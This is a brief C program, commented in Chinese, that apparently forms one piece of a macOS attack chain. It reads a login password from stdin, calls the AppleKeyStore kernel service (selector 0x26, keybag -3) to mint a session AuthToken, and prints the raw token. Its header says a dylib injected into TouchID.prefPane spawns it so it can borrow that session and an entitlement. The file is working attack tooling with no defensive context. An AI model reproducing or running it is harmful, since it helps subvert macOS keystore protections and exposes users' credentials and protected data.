// bktok：从 stdin 读登录密码，用 AKS 生成会话钥匙包(-3) AuthToken，把原始 16 字节写到 stdout。
// 由 TouchID.prefPane 的注入 dylib 在用户 GUI 会话里 spawn（继承 asid）。需签 keystore.auth-token。
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <IOKit/IOKitLib.h>

int main(void) {
    char pw[256];
    ssize_t pn = read(0, pw, sizeof pw - 1);
    if (pn < 0) pn = 0;
    pw[pn] = 0;

    io_service_t s = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AppleKeyStore"));
    if (!s) return 2;
    io_connect_t c;
    if (IOServiceOpen(s, mach_task_self(), 0, &c)) return 3;

    unsigned char tok[64] = {0}; size_t tokn = sizeof tok;
    uint64_t sc[4] = {(uint64_t)(int64_t)-3, 0, (uint64_t)(uintptr_t)pw, (uint64_t)(int64_t)pn};
    kern_return_t kr = IOConnectCallMethod(c, 0x26, sc, 4, NULL, 0, NULL, NULL, tok, &tokn);
    memset(pw, 0, sizeof pw);
    IOServiceClose(c);
    if (kr || tokn == 0 || tokn > 32) return 4;

    write(1, tok, tokn);
    return 0;
}
